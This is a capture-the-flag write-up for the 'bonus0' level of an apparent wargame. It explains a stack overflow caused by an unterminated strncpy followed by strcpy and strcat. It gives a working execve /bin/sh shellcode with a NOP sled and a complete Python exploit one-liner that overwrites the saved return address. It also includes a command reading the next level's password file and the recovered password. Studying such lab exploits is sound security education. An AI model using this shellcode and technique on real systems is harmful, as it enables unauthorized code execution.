# Intro

This guide describes the process used to exploit a stack-based buffer overflow in the bonus0 executable. The vulnerability is caused by a dangerous combination of fixed-size stack allocations, an unterminated `strncpy`, and a subsequent `strcat`.

The objective is to manipulate input sizes so the program fails to null-terminate a string, causing a concatenation function to write out-of-bounds, overwrite the saved return address `(EIP)`, and trigger execution of a shellcode payload stored in the environment.

---

# Exploit

The bonus0 binary contains a stack overflow logic flaw involving data passed between three functions: `<main>`, `<pp>`, and `<p>`. 

The exploit abuses how `strncpy` behaves when a source string is exactly the length of the destination buffer. Because the program does not manually terminate the string before calling `strcpy` and `strcat`, it becomes possible to:
* perfectly align two adjacent stack buffers
* eliminate the null terminator separating them
* force `strcpy` and `strcat` to read past intended bounds
* overwrite the saved return address in main
* redirect execution to spawn a shell


# Type of exploit

Stack-Based Buffer Overflow via Unterminated Strings
The vulnerability is caused by improper string termination assumptions before concatenation.

When `strncpy` copies exactly n bytes into a buffer of size n, it does not append a null byte `(\0)`. If a later function like `strcat` operates on that buffer, it reads sequentially through memory until it accidentally encounters a `\0`, treating adjacent memory as part of the string.

This allows the attacker to merge adjacent buffers and overflow the target destination string, overwriting stack control data.

---

# Step by step

## Step 0 - Execute the Binary
Start the binary normally to observe its behavior:

```bash
./bonus0
```

Initial output:
```bash
 - 
```

The program prompts for input twice, formats the two strings together, prints the result, and exits.

---

## Step 1 - Identify the Vulnerability

Before exploiting, we need to understand how the program reads our input.

```bash
objdump -d bonus0
```

We analyze the `<p>` function with

```bash
objdump -d bonus0 | sed -n '/<p>:/,/^$/p'
```

which handles reading the user input.

```bash
80484e1:    e8 9a fe ff ff             call   8048380 <read@plt>
...
80484f7:    e8 d4 fe ff ff             call   80483d0 <strchr@plt>
80484fc:    c6 00 00                   movb   $0x0,(%eax)
...
8048505:    c7 44 24 08 14 00 00 00    movl   $0x14,0x8(%esp)     ; Size: 20 bytes
...
8048517:    e8 d4 fe ff ff             call   80483f0 <strncpy@plt>
```

```C
void p(char *dest, char *prompt)
{
    char local_buf[4096];
    puts(prompt);
    read(0, local_buf, 4096);
    
    char *newline = strchr(local_buf, '\n');
    *newline = '\0'; // Strips the newline
    
    strncpy(dest, local_buf, 20); // Copies EXACTLY 20 bytes
}
```

### Result:
The vulnerability is exposed: `strncpy` copies up to 20 bytes (0x14). If we provide exactly 20 characters, the destination buffer will be completely full, and `strncpy` will not write a null-terminator.

---

## Step 2 - Stack analysis

Next, we look at the `<pp>` function, which calls `<p>` twice to fill two local buffers.

We analyze the stack frame of `<pp>` with
```bash
objdump -d bonus0 | sed -n '/<pp>:/,/^$/p'
```

to see where these buffers live in memory relative to each other.

```bash
804852e:    8d 45 d0                   lea    -0x30(%ebp),%eax    ; Buffer 1
8048534:    e8 7b ff ff ff             call   80484b4 <p>
...
8048541:    8d 45 e4                   lea    -0x1c(%ebp),%eax    ; Buffer 2
8048547:    e8 68 ff ff ff             call   80484b4 <p>
```

```C
void pp(char *final_dest)
{
    char buf1[20]; // Located at ebp-0x30
    char buf2[20]; // Located at ebp-0x1c
    
    p(buf1, " - ");
    p(buf2, " - ");
    
    strcpy(final_dest, buf1);
    strcat(final_dest, buf2); // Concatenates them into main's buffer
}
```

### Result:
By doing the math on the stack addresses, we find something critical:
* 0x1c (28) minus -0x30 (48) equals exactly 20 bytes.
The two buffers are perfectly adjacent in memory. There is no padding between them.

---

## Step 3 - Discover Buffer Collision

We now know:
1. buf1 and buf2 are touching in memory.
2. strncpy leaves buf1 unterminated if we feed it 20 bytes.

If we send exactly 20 'A's for the first input, and 20 'B's for the second input, the memory layout looks like this:

```bash
[ buf1 (20 bytes) ][ buf2 (20 bytes) ]\0
AAAAAAAAAAAAAAAAAAAABBBBBBBBBBBBBBBBBBBB\0
```

Because buf1 lacks a `\0`, when the program calls `strcpy(final_dest, buf1)`, it doesn't just copy the 20 'A's. It keeps reading right into buf2, copying 40 bytes into final_dest.
When `strcat(final_dest, buf2)` is called immediately after, it appends the 20 'B's again at the end of the 40 bytes, massively overflowing the final_dest buffer.

---

## Step 4 - Identify the Goal and Execution Path

We look at `<main>` with

```bash
objdump -d bonus0 | sed -n '/<main>:/,/^$/p'
```

to see where final_dest actually lives.

```bash
80485a4:    push   %ebp
...
80485aa:    sub    $0x40,%esp                ; Allocate 64 bytes on stack
80485ad:    lea    0x16(%esp),%eax
80485b1:    mov    %eax,(%esp)
80485b4:    call   804851e <pp>              ; Pass pointer to main's stack
```

The target destination buffer lives on `<main>'s` stack frame. By overflowing this buffer using the `strcpy/strcat` chain in `<pp>`, we can overwrite the saved Return Address `(EIP)` of `<main>`, taking control of the instruction pointer when main exits.

To execute a shell, we must carefully measure how many bytes it takes to reach main's `EIP`, and redirect it to a payload.

---

## Step 5 - Getting the offset

Before writing an exploit, we must find the exact distance to the `EIP`.

```bash
gdb ./bonus0
(gdb) run
```

Input a cyclic pattern or a measured string:
```text
AAAAAAAAAAAAAAAAAAAA
BBBBBBBBBBBBBBBBBBBB
```

After the program crashes, we inspect the registers to see where `EIP` was overwritten.


```bash
(gdb) info registers
eax            0x0	0
ecx            0xffffffff	-1
edx            0xb7fd28b8	-1208145736
ebx            0xb7fd0ff4	-1208152076
esp            0xbffff620	0xbffff620
ebp            0x42424242	0x42424242
esi            0x0	0
edi            0x0	0
eip            0x42424242	0x42424242
eflags         0x210286	[ PF SF IF RF ID ]
cs             0x73	115
ss             0x7b	123
ds             0x7b	123
es             0x7b	123
fs             0x0	0
gs             0x33	51

(gdb) x/32wx $esp
0xbffff620:	0x42424242	0xf4424242	0x00b7fd0f	0xb7fdc858
0xbffff630:	0x00000000	0xbffff61c	0xbffff6c0	0x00000000
0xbffff640:	0x0804824c	0xb7fd0ff4	0x00000000	0x00000000
0xbffff650:	0x00000000	0xed462fce	0xda034bde	0x00000000
0xbffff660:	0x00000000	0x00000000	0x00000002	0x08048400
0xbffff670:	0x00000000	0xb7ff26b0	0xb7e453e9	0xb7ffeff4
0xbffff680:	0x00000002	0x08048400	0x00000000	0x08048421
0xbffff690:	0x080485a4	0x00000002	0xbffff6b4	0x080485d0

```

### Calculating the Exact Offset:
By examining the memory state at the moment of the crash, we can trace exactly where the payload landed. The stack dump reveals `0xf4424242` starting at `0xbffff624`. Because x86 architecture is little-endian, this means the final `'B' (0x42)` of the second input was written at `0xbffff626`. Since exactly `20 'B's` were sent, counting backward 20 bytes places the beginning of the appended string at `0xbffff613`. The saved EIP is located at `0xbffff61c` (4 bytes below the crash ESP of `0xbffff620`). Measuring the distance from the input's starting point `(0xbffff613)` to the EIP `(0xbffff61c)` yields exactly `9 bytes`.

#### Equation:
```text
End Address (0xbffff626) - 20 bytes + 1 = Start Address (0xbffff613)
```
The saved `EIP` is located at `0xbffff61c` (4 bytes below the crash ESP of `0xbffff620`). Measuring the distance from the input's starting point to the `EIP` yields the exact padding required:
```text
EIP Location (0xbffff61c) - Start Address (0xbffff613) = 9 bytes
```
#### Memory map:
|Address      | Memory Content          | Register / Role |
|---|---|---|
|High Addr    | ...                     |   |
|0xbffff628   | 0x00b7fd0f              | Main's local stack data|
|0xbffff624   | 0xf4424242              | Overflowed data (Input 2 end)
|0xbffff620   | 0x42424242              | <-- ESP (Current Stack Pointer)
|0xbffff61c   | [ 0x42424242 ]          | <-- Saved EIP (Return Address)|
|0xbffff618   | [ 0x42424242 ]          | <-- Saved EBP (Frame Pointer)|
|0xbffff614   | 0x42424242              | Input 2 padding area|
|0xbffff613   | 0x424242...             | Start of strcat append point|
|Low Addr     | ...                     |   |


### Result:
By examining the crash state, we determine exactly how many padding bytes are required in the second input to align our target memory address directly over the saved `EIP`.

---

## Step 6 - Place Shellcode in the Environment variables
Because we don't have enough clean space to execute shellcode directly inside the heavily manipulated string buffers, we store the payload in an environment variable.

```bash
export PAYLOAD=$(python -c 'print "\x90"*100000 +"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\xb0\x0b\xcd\x80"')
```

### Payload Explanation:
The section following the NOP sled is a standard, null-byte-free 32-bit x86 shellcode designed to execute a system shell. It operates by setting up the CPU registers to invoke the execve system call `(syscall number 11). First, it clears the EAX register using an XOR operation `(xor eax, eax)` to create a zero without using literal null bytes (\x00), which would prematurely terminate string functions like `strcpy`. It pushes this zero onto the stack to act as a string terminator, followed by the string "//sh" and "/bin" in reverse order. It then points the EBX register to the top of the stack, establishing the first argument: the path "/bin//sh". Next, it builds an array of pointers on the stack for the execution arguments and points ECX to it. Finally, it loads the value 0xb (11) into EAX and triggers a kernel interrupt (int 0x80), instructing the operating system to execute `execve("/bin//sh", ["/bin//sh", NULL], NULL)` and hand over an interactive command prompt.


### Result:
We obtain a memory address pointing directly into our massive `NOP` sled . Because the `NOP` sled is huge, the exact address doesn't need to be perfectly precise, just close enough to land inside the sled.

---

Step 7 - Locating the approximate Environment Payloade Address in GDB

The shellcode address is found by examining the process environment and stack mapping within the debugger to locate where our PAYLOAD variable resides.

```bash
gdb ./bonus0
(gdb) start
(gdb) show environment PAYLOAD // check
(gdb) print (char *)getenv("PAYLOAD")
```

### Action:
1. Start the binary within GDB using `start so the process environment space is completely initialized in memory.
2. Verify the variable is successfully exported and loaded into the process workspace by running `show environment PAYLOAD`.
3. Execute `print (char *)getenv("PAYLOAD")`. This instructs GDB to call the runtime environment lookup function and cast the resulting pointer to a character string.

### Result:
Exanple (changes between executions):
```bash
(gdb) print (char *)getenv("PAYLOAD")
$1 = 0xbffe78e1 "\220\220\220\220\220..."
```
will use <ENV_PAYLOAD_ADDR> in latter steps to show build steps

GDB will print the precise memory address <ENV_PAYLOAD_ADDR> followed by the contents of your variable. Because our payload contains a massive NOP sled, you can use this address directly, or add a slight offset to it (e.g., adding 1000 bytes to the address) to ensure execution lands safely in the middle of the 0x90 sequence. This address will replace the macro in the final execution string.

## Step 8 - Construct the Advanced Payload Script

To ensure the target binary correctly reads our inputs as two separate strings without overlapping them in the I/O buffer, we must upgrade our payload generator to use precise timing and standard output flushing.

### Action:
1. Identify the core Python modules needed: 'struct' for address formatting, 'sys' for raw standard output control, and 'time' for execution delays.
2. Format the target address. Using 'struct.pack("<I", <ENV_PAYLOAD_ADDR>)' automatically converts the 32-bit hexadecimal address into the correct little-endian byte sequence, eliminating manual translation errors.
3. Construct 'input1' with 20 'A's to perfectly fill the first buffer and consume the null terminator.
4. Construct 'input2' with 9 'B's to reach the EIP offset, append the packed target address, and add 7 more 'B's. Adding these final 7 bytes is strictly required for the exploit to succeed. It pads the second input to exactly 20 bytes, forcing the program's read function to hit its maximum length limit. This prevents the binary from appending a newline (\n) or null byte (\x00) immediately after our injected address, which would truncate the exploit string or corrupt the memory layout.
5. Implement execution control: Instead of using 'print', which can buffer unpredictably, we use 'sys.stdout.write()' combined with 'sys.stdout.flush()'. Applying a 'time.sleep(0.5)' between the two writes guarantees the target program's first read() operation finishes entirely before the second string is sent.

### Result
### Command Setup:
(python -c 'import struct, sys, time; \
target = struct.pack("<I", <ENV_PAYLOAD_ADDR>); \
input1 = "A"*20; \
input2 = "B"*9 + target + "B"*7; \
sys.stdout.write(input1 + "\n"); \
sys.stdout.flush(); \
time.sleep(0.5); \
sys.stdout.write(input2 + "\n"); \
sys.stdout.flush()'; cat) | ./bonus0

---

## Step 8 - Execute the Exploit

We execute the Python one-liner to precisely stream the constructed payload into the target binary and catch the resulting shell.

```bash
(python -c 'import struct, sys, time; \
target = struct.pack("<I", <ENV_PAYLOAD_ADDR>); \
input1 = "A"*20; \
input2 = "B"*9 + target + "B"*7; \
sys.stdout.write(input1 + "\n"); \
sys.stdout.flush(); \
time.sleep(0.5); \
sys.stdout.write(input2 + "\n"); \
sys.stdout.flush()'; cat) | ./bonus0
```

### Action:
1. Confirm Payload ENV is exported and you have correct<ENV_PAYLOAD_ADDR>
2. Execute the command sequence in the terminal. 
3. The Python script injects input1, waits half a second, and then injects input2 directly into the binary's standard input stream.
4. The binary concatenates the provided strings, causing the strcat function to overflow the local stack frame.
5. The saved EIP is overwritten by our accurately placed environment address (<ENV_PAYLOAD_ADDR>).
5. The 'cat' command takes over immediately after Python exits, holding the standard input pipe open so we can interact with the process.

### Result:
Starts shell.

## Step 10 – Retrieve the Password

After successful execution, the password may be retrieved as instructed in the subject.

```bash
cat /home/user/bonus1/.pass
```

The password should then be recorded for use in the next level.

---

# Summary cheat sheet

|Command / Component     | Action          | Purpose |
|---|---|---|
|export PAYLOAD=...      | Stores payload  | Provides a safe, large execution space|
|print "A"*20            | Fills buf1      | Eliminates null terminator, bridging buffers|
|9 bytes      | Fills stack     | Bridges the gap between buffer and saved `EIP`|
|<ENV_PAYLOAD_ADDR> | Overwrites `EIP  | Redirects execution flow to the shellcode|
|cat                     | Keeps open      | Prevents spawned shell from immediately closing|


# Why this works

The exploit works because of a cascading failure in string handling. The programmer allocated exactly 20 bytes for buf1 and used `strncpy(buf1, input, 20)`. They assumed it would act like a standard C string. Because the compiler placed buf1 and buf2 adjacent to each other on the stack without padding, filling buf1 seamlessly merged it with buf2. When `strcpy` was later called, it copied both buffers as if they were one massive string, causing a catastrophic buffer overflow in main's stack frame and giving the attacker total control over the return address.

# Pass

```text
cd1f77a585965341c37a1774a1d1686326e1fc53aaa5459c840409d4d06523c9
``` 